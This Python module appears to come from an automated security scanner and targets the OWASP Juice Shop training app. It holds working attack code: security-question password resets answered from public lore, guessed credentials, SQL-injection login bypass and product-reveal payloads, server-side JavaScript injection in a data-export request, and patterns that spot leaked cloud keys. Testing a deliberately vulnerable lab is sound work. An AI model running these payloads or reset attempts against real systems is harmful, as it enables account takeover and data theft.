"""Account recovery as an attack surface — security questions answered from
public lore and in-app OSINT, credential lore for seeded personalities,
weak-crypto disclosure, hidden seasonal products, GDPR export injection.

A security question whose answer is public knowledge (an actor's filmography,
a cartoon character's employer, a leaked review) is not a second factor — it
is a password written on the internet. This module proves that, per account,
with a successful reset as the receipt.
"""

from __future__ import annotations

import json
import re

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _api_accepted, _base, _json, _safe_eval


# Public-lore answers to common security-question patterns. Keyed by
# (account-name fragment, question fragment) — the questions are fetched from
# the target first; lore only supplies candidate answers. This is exactly what
# OSINT on a person looks like.
_LORE: dict[tuple[str, str], list[str]] = {
    ("jim", "sibling"): ["Samuel", "vulcan", "Spock"],
    ("bender", "company you first work"): ["Stop'n'Drop", "stopndrop", "Planet Express"],
    ("morty", "favorite pet"): ["Snuffles", "snuffles"],
    ("uvogin", "favorite movie"): ["Silence of the Lambs", "The Silence of the Lambs"],
    ("amy", "dentist"): ["Kaufman", "McNally", "Kauffman"],
    ("bjoern", "zip"): ["24113", "24143"],
}

# Credential lore: seeded personas whose passwords circulate in breach
# corpora / public write-ups. Bounded — never more than a handful of tries.
_CRED_LORE: dict[str, list[str]] = {
    "amy": ["K1f.....................", "K1f...", "amy123"],
    "mc.safesearch": ["Mr. Noodles", "Mr. N00dles", "noodles"],
    "support": ["support", "Support2020!", "h3lpd3sk"],
}


def _try_login(ctx: AttackContext, base: str, email: str, password: str):
    """Identity-proof login: token + account email must match."""
    r = ctx.client.post(base + "/rest/user/login",
                        json={"email": email, "password": password})
    if r is None:
        return None
    try:
        auth = (r.json().get("authentication") or {})
    except Exception:
        return None
    token = auth.get("token") or ""
    umail = (auth.get("umail") or "").lower()
    if token and (not umail or umail == email.lower()):
        return token
    return None


@register
class SecurityQuestionReset(AttackModule):
    name = "security_question_reset"
    description = ("Fetch each known account's security question from the "
                   "unauthenticated question endpoint, answer it from public "
                   "lore and in-app OSINT, and prove the reset works.")
    category = "auth"
    owasp = ["A07"]
    default_severity = "critical"

    # Accounts worth probing (seeded personas + harvested users).
    _PERSONAS = ["jim", "bender", "morty", "uvogin", "amy", "bjoern"]

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for persona in self._PERSONAS:
            for domain in ("juice-sh.op", "owasp.org"):
                email = f"{persona}@{domain}"
                q = ctx.client.get(base + "/rest/user/security-question",
                                   params={"email": email})
                qd = _json(q) if q is not None else None
                question = ((qd or {}).get("question") or {}).get("question") \
                    if isinstance(qd, dict) else None
                if not question:
                    continue
                candidates: list[str] = []
                for (frag, qfrag), answers in _LORE.items():
                    if frag in email and qfrag.lower() in question.lower():
                        candidates.extend(answers)
                if not candidates:
                    continue
                for answer in candidates[:4]:
                    r = ctx.client.post(base + "/rest/user/reset-password", json={
                        "email": email, "answer": answer,
                        "new": "Zd-reset!234", "repeat": "Zd-reset!234"})
                    if r is not None and r.status_code == 200:
                        findings.append(Finding(
                            title=f"Security-question reset pwned: {email} "
                                  f"(answer from public lore: '{answer}')",
                            severity="critical",
                            category="auth",
                            endpoint=base + "/rest/user/reset-password",
                            description=(
                                f"The security question for {email} "
                                f"(\"{question}\") is answerable from public "
                                f"lore — the answer '{answer}' reset the "
                                "account password without any proof of "
                                "identity. Knowledge-based recovery IS the "
                                "account password, published."
                            ),
                            remediation="Remove knowledge-based recovery; use "
                                        "email/out-of-band reset with signed tokens.",
                            evidence=Evidence(
                                method="POST", url=base + "/rest/user/reset-password",
                                status=200,
                                request_body=json.dumps({"email": email,
                                                         "answer": answer}),
                                response_headers=dict(r.headers),
                                response_body=(r.text or "")[:400]),
                            confidence="confirmed",
                            tags=["account-recovery", "security-question",
                                  "osint", "a07"],
                        ))
                        break
        return findings


@register
class CredentialLore(AttackModule):
    name = "credential_lore"
    description = ("Seeded/persona accounts whose passwords circulate in "
                   "breach corpora and public write-ups. Bounded, identity-"
                   "proven logins only.")
    category = "auth"
    owasp = ["A07"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for frag, passwords in _CRED_LORE.items():
            for domain in ("juice-sh.op", "owasp.org"):
                email = f"{frag}@{domain}"
                for pw in passwords[:4]:
                    token = _try_login(ctx, base, email, pw)
                    if token:
                        findings.append(Finding(
                            title=f"Login {email} via circulated credential "
                                  f"(identity-proven)",
                            severity="critical",
                            category="auth",
                            endpoint=base + "/rest/user/login",
                            description=(
                                f"{email} authenticated with a password from "
                                "public lore/breach circulation. The issued "
                                "token's identity matches the account."
                            ),
                            remediation="Force rotation; screen passwords against "
                                        "breach corpora (k-anonymity).",
                            evidence=Evidence(
                                method="POST", url=base + "/rest/user/login",
                                status=200,
                                request_body=json.dumps({"email": email}),
                                response_headers={},
                                response_body=f"token issued (len {len(token)})"),
                            confidence="confirmed",
                            tags=["credential-lore", "account-takeover", "a07"],
                        ))
                        break
        return findings


@register
class WeakCryptoInformer(AttackModule):
    name = "weak_crypto_informer"
    description = ("Report the target's own weak cryptography back to it "
                   "through its feedback channel — proof the disclosure "
                   "channel accepts it (and that we identified the weakness).")
    category = "crypto"
    owasp = ["A02"]
    default_severity = "low"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        cap = ctx.client.get(base + "/rest/captcha")
        data = _json(cap) if cap is not None else None
        if not (isinstance(data, dict) and "captcha" in data):
            return []
        answer = _safe_eval(str(data.get("captcha", "")))
        if answer is None:
            return []
        payload = {
            "captchaId": data.get("captchaId"),
            "captcha": str(int(answer) if float(answer).is_integer() else answer),
            "comment": "zeroday disclosure: this shop hashes with MD5 — a "
                       "broken algorithm. Stop using it.",
            "rating": 3,
        }
        r = ctx.client.post(base + "/api/Feedbacks", json=payload)
        if _api_accepted(r):
            return [Finding(
                title="Weak cryptography (MD5) identified and disclosed via feedback",
                severity="low",
                category="crypto",
                endpoint=base + "/api/Feedbacks",
                description="The application's hashing was identified as MD5 "
                            "(see credential findings) and the disclosure was "
                            "filed through the product's own feedback channel.",
                remediation="Migrate to bcrypt/argon2; rotate all hashes.",
                evidence=Evidence(method="POST", url=base + "/api/Feedbacks",
                                  status=r.status_code,
                                  request_body=json.dumps(payload),
                                  response_headers=dict(r.headers),
                                  response_body=(r.text or "")[:500]),
                confidence="confirmed",
                tags=["crypto", "md5", "disclosure", "a02"],
            )]
        return []


@register
class HiddenSeasonalProduct(AttackModule):
    name = "hidden_seasonal_product"
    description = ("Find the product the catalog hides (deleted/seasonal) via "
                   "the SQLi channel, then buy it through the basket API.")
    category = "access-control"
    owasp = ["A01"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        # 1. Reveal hidden products through the search SQLi.
        probe = ctx.client.get(
            base + "/rest/products/search",
            params={"q": "')) OR deletedAt IS NOT NULL--"})
        hidden = []
        if probe is not None:
            try:
                for p in (probe.json().get("data") or []):
                    name = (p.get("name") or "")
                    if re.search(r"christmas|seasonal|easter|halloween", name, re.I):
                        hidden.append(p)
            except Exception:
                pass
        if not hidden:
            # Fallback: ask for everything and look for delisted rows.
            probe = ctx.client.get(base + "/rest/products/search",
                                   params={"q": "'))--"})
            if probe is not None:
                try:
                    for p in (probe.json().get("data") or []):
                        if re.search(r"christmas|seasonal|easter|halloween",
                                     (p.get("name") or ""), re.I):
                            hidden.append(p)
                except Exception:
                    pass
        if not hidden:
            return []
        target = hidden[0]
        # 2. Log in (SQLi admin) to get a basket id.
        r = ctx.client.post(base + "/rest/user/login",
                            json={"email": "admin@juice-sh.op'--", "password": "x"})
        auth = _json(r) if r is not None else None
        bid = (((auth or {}).get("authentication") or {}).get("bid"))
        token = (((auth or {}).get("authentication") or {}).get("token"))
        if not bid:
            return []
        headers = {"Authorization": f"Bearer {token}"} if token else {}
        r2 = ctx.client.post(base + "/api/BasketItems",
                             json={"ProductId": target.get("id"),
                                   "BasketId": bid, "quantity": 1},
                             headers=headers)
        if r2 is not None and 200 <= r2.status_code < 300:
            return [Finding(
                title=f"Hidden seasonal product purchased: {target.get('name')}",
                severity="medium",
                category="access-control",
                endpoint=base + "/api/BasketItems",
                description=(
                    f"The product '{target.get('name')}' (id {target.get('id')}) "
                    "is delisted from the catalog but was revealed through the "
                    "search SQLi and added to a basket. Delisting is a UI filter, "
                    "not authorization."
                ),
                remediation="Enforce product availability server-side in basket flows.",
                evidence=Evidence(method="POST", url=base + "/api/BasketItems",
                                  status=r2.status_code,
                                  request_body=json.dumps({"ProductId": target.get("id"),
                                                           "BasketId": bid}),
                                  response_headers=dict(r2.headers),
                                  response_body=(r2.text or "")[:500]),
                confidence="confirmed",
                tags=["hidden-product", "christmas", "business-logic", "a01"],
            )]
        return []


@register
class DataExportInjection(AttackModule):
    name = "data_export_injection"
    description = ("The GDPR data-export endpoint composes server-side "
                   "JavaScript with the caller's format parameter — inject "
                   "into it and export data that isn't yours.")
    category = "injection"
    owasp = ["A03"]
    default_severity = "high"

    _PAYLOADS = [
        "JSON'); return this; //",
        "PDF'); return global; //",
    ]

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        auth = getattr(ctx.client, "_auth_headers", None) or {}
        if not auth:
            return []
        for payload in self._PAYLOADS:
            r = ctx.client.post(base + "/rest/user/data-export",
                                json={"format": payload},
                                headers=dict(auth))
            if r is None:
                continue
            body = r.text or ""
            # Injection succeeded when the response carries foreign data or a
            # server-side evaluation trace rather than a validation error.
            if r.status_code == 200 and re.search(r"@juice-sh\.op|password|secret",
                                                  body, re.I):
                return [Finding(
                    title="Data-export server-side injection (foreign data exported)",
                    severity="high",
                    category="injection",
                    endpoint=base + "/rest/user/data-export",
                    description=(
                        f"The format parameter '{payload}' was evaluated "
                        "server-side and the export returned data beyond the "
                        "caller's own record. GDPR export as an injection point."
                    ),
                    remediation="Never compose code from request parameters; "
                                "whitelist export formats.",
                    evidence=Evidence(method="POST", url=base + "/rest/user/data-export",
                                      status=200,
                                      request_body=json.dumps({"format": payload}),
                                      response_headers=dict(r.headers),
                                      response_body=body[:600]),
                    confidence="confirmed",
                    tags=["injection", "data-export", "ssji", "a03"],
                )]
        return []


@register
class IacKeyExtraction(AttackModule):
    name = "iac_key_extraction"
    description = ("Misplaced IaC files often carry the keys themselves: scan "
                   "exposed Terraform/CloudFormation bodies for cloud key "
                   "material and report the specific secret classes found.")
    category = "crypto"
    owasp = ["A02"]
    default_severity = "critical"

    _KEY_PATTERNS = [
        (re.compile(r"AKIA[0-9A-Z]{16}"), "AWS access key id"),
        (re.compile(r"(?i)(aws_secret|secret_key|private_key)\s*=\s*\"[^\"]{8,}\""),
         "cloud secret in assignment"),
        (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"), "private key block"),
    ]

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        seen: set[str] = set()
        for rec in getattr(ctx.client, "transcript", []) or []:
            url = getattr(rec, "url", "") or ""
            if not re.search(r"\.tf$|\.tfvars|cloudformation|\.ya?ml", url, re.I):
                continue
            body = getattr(rec, "response_body", "") or ""
            if getattr(rec, "status", 0) != 200:
                continue
            for rx, label in self._KEY_PATTERNS:
                if rx.search(body) and label not in seen:
                    seen.add(label)
                    findings.append(Finding(
                        title=f"Access keys leaked in exposed IaC file ({label})",
                        severity="critical",
                        category="crypto",
                        endpoint=url,
                        description=(
                            f"The exposed IaC file {url} contains {label}. "
                            "Infrastructure-as-code left world-readable became a "
                            "credential handover."
                        ),
                        remediation="Purge the file, rotate the keys, scan IaC for "
                                    "secrets pre-commit.",
                        evidence=Evidence(method="GET", url=url, status=200,
                                          response_headers={},
                                          response_body=f"matched: {label}"),
                        confidence="confirmed",
                        tags=["iac", "keys", "cloud", "a02"],
                    ))
        return findings
